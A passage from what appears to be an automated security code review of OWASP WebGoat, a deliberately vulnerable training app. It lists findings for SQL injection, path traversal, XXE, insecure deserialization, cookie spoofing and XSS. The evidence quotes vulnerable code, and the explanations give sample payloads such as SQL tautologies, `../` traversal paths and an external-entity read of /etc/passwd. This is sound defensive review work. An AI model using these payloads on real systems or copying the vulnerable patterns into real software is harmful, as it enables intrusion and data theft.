- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query string. An attacker who can submit a crafted JWT can inject arbitrary SQL (e.g., `' OR '1'='1` or UNION-based payloads) to read the `jwt_keys` table, extract signing keys, and forge valid tokens. This defeats the intended authentication/authorization of the endpoint and can lead to account takeover (e.g., impersonating the privileged user the lesson checks for). The fix is to use a parameterized query (`PreparedStatement` with `?`) and validate/whitelist the `kid` value.

Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional for the lesson; it should not be deployed as-is in a real environment.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Credentials logged in plaintext (Base64-encoded) at startup
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated Admin password is written to the application log at startup. Base64 is only an encoding, not encryption, so anyone with read access to the log (log aggregators, log viewers, backup systems, or log-shipping pipelines) can decode it and authenticate as Admin via the `/LogSpoofing/log-bleeding` endpoint. Note this is the intentional design of the WebGoat "Log Bleeding" lesson, but as written it is a genuine sensitive-data-in-logs weakness and should not be present in any non-training deployment.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Incomplete newline sanitization enables log spoofing / log forging
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```
username = username.replace("\n", "<br/>");
```
- **Explanation**: Only the LF character (`\n`) is neutralized. Carriage returns (`\r`), CRLF sequences, and Unicode line/paragraph separators (e.g. `\u2028`, `\u2029`, `\u0085`) are left intact. If this value is written to a log or rendered, an attacker can inject additional log lines / forged entries (e.g. `user\r\nadmin logged in`), corrupting log integrity and enabling spoofed audit trails. The subsequent `<p>`/`<div>` filter does not address this and is bypassable.

Note: this file is part of OWASP WebGoat, an intentionally vulnerable training application, so the weakness is by design for the lesson; it should not be treated as a production-safe pattern.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable short salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Passwords are hashed with a fast, unsalted-per-user SHA-256 using a static, short, predictable salt and the username concatenated. An attacker who obtains the stored/displayed hash (or the salt) can precompute/brute-force passwords offline at high speed, and identical salts across users make batch cracking and rainbow-table-style attacks feasible. This is a concrete weakness rather than a code-quality issue.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user-listing endpoints (IDOR / broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:54`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The endpoint returns every user in the repository with no authentication or authorization check. Any unauthenticated/low-privilege caller can enumerate all users (and any fields exposed by `DisplayUser`), disclosing user data. The HTML variant at line 34 (`listUsers`) has the same flaw.

### [HIGH] Missing authorization on user-creation endpoint (including the "admin-fix" path)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
  }
```
- **Explanation**: The POST handler is mapped to both `access-control/users` and `access-control/users-admin-fix` with no `@CurrentUsername`/admin check (unlike the GET handler at line 65, which verifies `currentUser.isAdmin()`). Any caller can create users — including admin-privileged accounts — by posting a `User` object, bypassing the intended admin-only protection on the "fix" path.

### [MEDIUM] Weak/constant password salt used for user display
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt) / CWE-327
- **Evidence**:
```
      for (User user : allUsers) {
        displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
      }
```
- **Explanation**: All users are rendered/serialized with a single shared constant salt (`PASSWORD_SALT_SIMPLE`) rather than a per-user random salt. If `DisplayUser` derives or exposes password-derived values, identical passwords across users produce identical outputs and the constant salt provides no protection against precomputation/rainbow-table attacks. (The admin path uses a different constant, `PASSWORD_SALT_ADMIN`, which does not fix the underlying weakness.)

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open redirect via unvalidated `url` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` parameter is concatenated directly into the redirect target with no validation, so any external URL (e.g., `https://attacker.example/phish`) is honored. An attacker can craft a link to `/OpenRedirect/realRedirect?url=<external-url>` that bounces victims to a malicious site, enabling phishing, credential harvesting, or OAuth/session-token leakage if the redirect is used in flows that carry state. Note this is explicitly labeled as an intentionally vulnerable lesson in WebGoat (a training application), so it is expected behavior for the training environment rather than an accidental defect; it should not be deployed as-is in a production application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile upload filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is used unsanitized as the file name within the upload directory. A value like `../../../etc/cron.d/evil` (or an absolute path) causes the uploaded content to be written outside the intended `PathTraversal/<username>` directory, allowing arbitrary file write with attacker-controlled content (e.g., overwriting files the application can write).

### [HIGH] Arbitrary directory deletion via unsanitized username
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is concatenated directly into the path and the resulting directory is deleted recursively. If `username` contains `../` segments (or is otherwise attacker-influenced), `uploadDirectory` resolves outside `PathTraversal/`, and `FileSystemUtils.deleteRecursively` will delete arbitrary directories/files writable by the application — a destructive arbitrary-file-deletion primitive.

### [LOW] Profile picture read uses wrong file (index 0 instead of filtered file)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-732
- **Evidence**:
```
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters for `.jpg`/`.png` files but then opens `profileDirectoryFiles[0]` regardless of the filter result, so the served "profile picture" may be an arbitrary file in the directory (e.g., a non-image file), leaking its contents as base64 in the response.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insufficient path traversal sanitization in profile upload fix
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The "fix" only strips the literal substring `../`, which is trivially bypassed. Inputs such as `....//` (which reduces to `../` after the replace), `..\\` (backslash separator on Windows), or mixed/encoded variants still yield traversal sequences, so an attacker can write/read files outside the intended directory. Because the value is used to build the upload path, this defeats the intended protection and re-enables arbitrary file write/read (e.g., overwriting files or escaping the profile directory). A robust fix would canonicalize the path and verify the resolved path stays within the allowed base directory, rather than doing a naive substring removal.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded characters bypassing the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw query string for literal `..` and `/`, but `request.getParameter("id")` URL-decodes the value before it is used to build the file path. An attacker can send e.g. `/PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret` — the raw query string contains neither `..` nor `/`, so the request passes the check, while the decoded `id` becomes `../path-traversal-secret`. `new File(catPicturesDirectory, "../path-traversal-secret.jpg")` then resolves outside the intended `cats` directory. Because the filename check at line 103 matches on `getName()` (`path-traversal-secret.jpg`), the secret file is served back as a JPEG body. On Windows, backslash sequences (`%5c`) are likewise not blocked. This is a classic filter-bypass path traversal (CWE-22).

### [MEDIUM] Directory listing / file enumeration in the 404 branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested picture does not exist, the endpoint returns the comma-delimited list of every file in the parent directory of the constructed path. Combined with the traversal bypass above, an attacker can point `id` at an arbitrary directory (e.g. `../../`) and enumerate its contents, leaking filenames and structure of the server filesystem. Even without traversal, this discloses the contents of the `PathTraversal` directory.

Note: this file is part of WebGoat, a deliberately vulnerable training application, so these flaws are intentional lesson material; they are reported here as concrete, exploitable weaknesses in the code as written.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — unsanitized ZIP entry paths written to disk
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: Zip entry names are used directly as file paths with no validation that the resolved path stays inside `tmpZipDirectory`. A malicious ZIP containing entries like `../../<target>` (or absolute paths) causes `Files.copy` to write attacker-controlled content outside the intended directory, enabling arbitrary file overwrite/write with the privileges of the application process. (Note: this is the intentionally vulnerable lesson this class implements for the WebGoat path-traversal exercise.)

### [MEDIUM] Unsanitized original filename used in path resolution
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is only checked for a `.zip` suffix (line 58), not for path separators or traversal sequences. A filename such as `../../<path>.zip` (or an absolute path) makes `resolve` place the uploaded archive outside `tmpZipDirectory`, allowing the attacker to control where the uploaded file is written.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Cookie-based authentication without integrity protection (spoofable session token)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity) / CWE-565
- **Evidence**:
```
String newCookieValue = EncDec.encode(lowerCasedUsername);
...
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
```
- **Explanation**: The `spoof_auth` cookie carries only an encoded (not signed/encrypted) username. Any client can base64/decode-encode an arbitrary username (e.g. `tom`) and submit it as the cookie value; `cookieLoginFlow` decodes it and grants the attacker the `tom` account state (`success(this)`). This is the intended lesson mechanic in WebGoat, but as written the token has no HMAC/signature or server-side session binding, so authentication is fully spoofable by anyone who can read the encoding scheme.

### [MEDIUM] Hardcoded credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Credentials (including the attack target `tom`) are embedded in source. In a real deployment this would allow anyone with source access to authenticate as those users; in WebGoat this is deliberate for the training exercise, but it must never be shipped as a production authentication mechanism.

Note: This file is part of WebGoat, an intentionally vulnerable training application, so the cookie-spoofing behavior is the designed lesson rather than an accidental defect. The findings above describe the weaknesses as written; they should not be treated as defects to "fix" in the training context.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Weak, reversible, unauthenticated encoding for security-sensitive values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-327
- **Evidence**:
```
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is a reversible transform (lowercase + salt, reverse, hex, Base64) with no MAC/signature and no secret key. Anyone who can read the encoded value can decode it and, more importantly, can construct valid-looking encoded values by reversing the same steps, because the salt is only a runtime random string, not a secret and not verified by an integrity check. This allows tampering/forgery of encoded cookie/session-like values rather than providing confidentiality or authenticity. It is also not a substitute for authenticated encryption; `decode` additionally assumes the decoded payload is at least `SALT.length()` bytes and can throw on malformed input.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

_No vulnerabilities found._

Note: this file is WebGoat's intentionally vulnerable "SQL Injection Advanced 6a" lesson. The string-concatenated query (`"SELECT * FROM user_data WHERE last_name = '" + accountName + "'"`) and the `unionQueryChecker` regex are deliberate, documented teaching artifacts — the lesson exists to demonstrate SQL injection (including UNION-based extraction) to learners. There is no hidden, unintended flaw here beyond the designed lesson behavior, so it is not a real exploitable vulnerability in the sense this review is meant to flag. If this code were copied into a production application, the same pattern would be a critical SQL injection (CWE-89), but as shipped in WebGoat it is by design.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL statement executed via `Statement`, with no parameterization or escaping. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1` or destructive statements such as `DROP TABLE access_log`) to read, modify, or delete data. Note: this file is part of WebGoat, an intentionally vulnerable training application, so the injection is by design for the lesson — it should not be deployed outside the training environment.

_Note: This is an intentionally vulnerable lesson in the WebGoat training application; the injection is the intended subject of the lesson rather than an accidental defect._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL injection via string concatenation of `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL statement (only `login_count` is bound via `setInt`). An attacker can supply an `accountName` such as `1 OR 1=1 --` (or a UNION-based payload) to alter the query, bypass the intended filter, and read/modify data beyond the intended row. Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional for the lesson — it should not be treated as a production-safe pattern. In any real deployment it would allow unauthorized data access and, depending on the database, further exploitation.

_Note: The reflected `queryString` (which embeds the raw `accountName`) is also echoed back in the response output; if the consumer renders it without escaping, it could additionally enable reflected XSS, but that depends on the rendering layer and is not confirmed here._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: User-controlled `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `Statement.executeQuery`. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`) to bypass the `auth_tan` check, read/modify/delete employee records, or exfiltrate data.

### [MEDIUM] Reflected/stored XSS via unescaped result rendering
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<th>" + resultsMetaData.getColumnName(i) + "</th>");
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Column names and cell values from the database are concatenated into an HTML table without any output encoding and returned as the response body. Any HTML/JavaScript stored in the `employees` table (or reflected via injected query results) is rendered in the browser, allowing script execution in the user's session.

### [LOW] Exception messages reflected into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-209
- **Evidence**:
```
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: Raw exception messages (which can embed the attacker-supplied query/input) are concatenated into the HTML response without encoding, leaking internal details and potentially reflecting attacker-controlled markup.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL injection via string concatenation in attack query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed without parameterization or escaping. An attacker can supply crafted input (e.g., `' OR '1'='1` or a UNION/UPDATE payload) to alter the query's logic, read or modify the `employees` table, and bypass the intended integrity check. Note this is the intentional design of the WebGoat training lesson, but as written the code is a textbook injectable query.

### [LOW] Unescaped exception message reflected into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw `SQLException.getMessage()` is concatenated into an HTML fragment that is rendered as output. If the exception message echoes attacker-controlled input (e.g., the injected query text), it can be reflected into the page, enabling HTML/script injection in the lesson response.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization via XStream `fromXML` on attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is passed directly to `XStream.fromXML()`, which deserializes attacker-supplied XML into Java objects. With a class loader set and an alias registered, an attacker can craft XML that instantiates arbitrary classes reachable from the classpath (e.g., gadget chains), leading to remote code execution or other impact. Note: this is the intended, deliberately vulnerable behavior of the WebGoat "Vulnerable Components" lesson (it demonstrates CVE-2013-7285-style XStream deserialization), so it is not a defect to fix in the training application itself — but as a code review finding, it is a genuine insecure-deserialization pattern and must not be copied into production code. In a real application, this should be replaced with a safe parser (e.g., a strict JSON/XML binding with a whitelisted type set, or a hardened deserializer) and the payload should never be deserialized into arbitrary classes.

_Note: This file is part of the intentionally vulnerable WebGoat training application; the weakness is by design for the lesson. No other vulnerabilities (e.g., injection, hardcoded secrets) are present in this file._

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected XSS via unsanitized `field1` output (intentional WebGoat lesson)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: `field1` is reflected into the HTML response without encoding, so a payload such as `<script>alert(1)</script>` executes in the browser. Note this is the deliberate, by-design behavior of the WebGoat training lesson (the `XSS_PATTERN` check on `field2` and the success/failure logic exist to teach reflected XSS), not an accidental defect — it is not a vulnerability to fix in a production deployment. The `field2` check is also trivially bypassable (e.g., case/whitespace variations, or payloads not matching the regex), which is again the intended lesson mechanic.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

Note: this file is part of WebGoat, an intentionally vulnerable training application, so the XXE parsing itself (`comments.parseXml(commentStr, false)`) is the designed lesson behavior, not a defect to fix. The concrete weakness below is a logic flaw in the assignment's success check.

### [LOW] Empty-string success check grants lesson completion without solving it
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:74`
- **CWE**: CWE-754 (Improper Check for Unusual or Exceptional Conditions)
- **Evidence**:
```java
var fileContentsForUser = userToFileContents.getOrDefault(user, "");

// Solution is posted by the user as a separate comment
if (commentStr.contains(fileContentsForUser)) {
  return success(this).build();
}
```
- **Explanation**: If the user has not been initialized (or `initialize()` was never called / the entry was removed), `fileContentsForUser` defaults to `""`. `String.contains("")` is always `true`, so any request body — even an empty or arbitrary comment — returns `success(this).build()`, marking the XXE lesson complete without any file disclosure. The same pattern at line 80 (`fileContentsForUser.contains(comment.getText())`) is true whenever the parsed comment text is empty, causing the "Nice try" overwrite to trigger spuriously.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in `parseXml` when security is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: When `securityEnabled` is `false`, no external-entity/DTD restrictions are applied to the `XMLInputFactory`, and the JAXB unmarshaller is fed attacker-controlled XML via `StringReader`. An attacker who can submit XML to this method can supply a DTD with external entities (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, exfiltrate data, or trigger outbound requests (SSRF), depending on the parser's entity-resolution behavior. The `securityEnabled` flag is caller-controlled, so the protection is opt-in and easily bypassed/omitted. Note this is the intentional vulnerable state of the WebGoat XXE lesson, but as written the code path is a real, exploitable XXE sink.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [MEDIUM] Stack trace disclosure to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: The raw exception stack trace (including internal class names, package paths, and library versions) is serialized into the HTTP response returned to the caller. An unauthenticated/low-privilege client can use this to map the application's internal structure and dependencies, aiding further exploitation.

### [HIGH] XML parser invoked on attacker-controlled input with external entities not disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The request body is attacker-controlled and is parsed as XML whenever the attacker sets the `Content-Type` header to an XML media type. The `false` argument to `parseXml` indicates external-entity processing is not disabled, so a crafted XML payload (e.g., a DOCTYPE with an external entity) can trigger XXE — file disclosure, SSRF, or denial of service depending on the parser configuration. This is the intentional flaw of the XXE lesson, but as written the endpoint exposes it to any client that can reach `/xxe/content-type`.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [SEVERITY] HIGH Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: `multipartFile.getOriginalFilename()` is attacker-controlled and is used directly in `Path.resolve()` without any normalization or validation. A filename containing `../` (e.g. `../../../etc/cron.d/evil` or `..\..\` on Windows) resolves outside the per-user `destinationDir`, causing the uploaded content to be written to an arbitrary path writable by the application process. `Files.deleteIfExists(destinationFile)` additionally allows deletion of an existing file at the resolved path. This is arbitrary file write/delete with the privileges of the server process.

### [SEVERITY] MEDIUM Path traversal via authenticated username in upload/listing paths
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
```
- **Explanation**: `username` comes from `authentication.getName()` and is concatenated into the destination directory without sanitization. If the authenticated principal name contains path separators or `..` segments, `new File(fileLocation, username)` resolves outside `fileLocation`, so uploads and file listings operate on an attacker-influenced directory. The same unsanitized username is also embedded into the `link` in `getFiles` (line 125), which can produce malformed/traversal-like URLs.

### [SEVERITY] LOW Information disclosure of server file location
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(path = "/file-server-location", ...)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the absolute server-side upload directory path to any caller, disclosing internal filesystem layout that can aid further attacks (e.g., path traversal targeting).

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary file read via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The handler maps the `/files/**` URL pattern directly onto a filesystem location with no path sanitization or canonicalization. A request containing `..` segments (e.g. `/files/../../../etc/passwd` or encoded variants such as `/files/%2e%2e/%2e%2e/...`) is resolved against the configured `fileLocation`, allowing an attacker to read arbitrary files readable by the application process outside the intended directory. Impact is disclosure of sensitive files (application config, credentials, keys) depending on the deployment. Note the interceptor registered in `addInterceptors` does not add path patterns, so it does not reliably restrict access to this handler.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (e.g., POST to `/files`, `/requests`, or authenticated endpoints) can be triggered by a malicious third-party site using the victim's session cookies. An attacker can craft cross-site requests that perform actions on behalf of an authenticated user without their consent.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
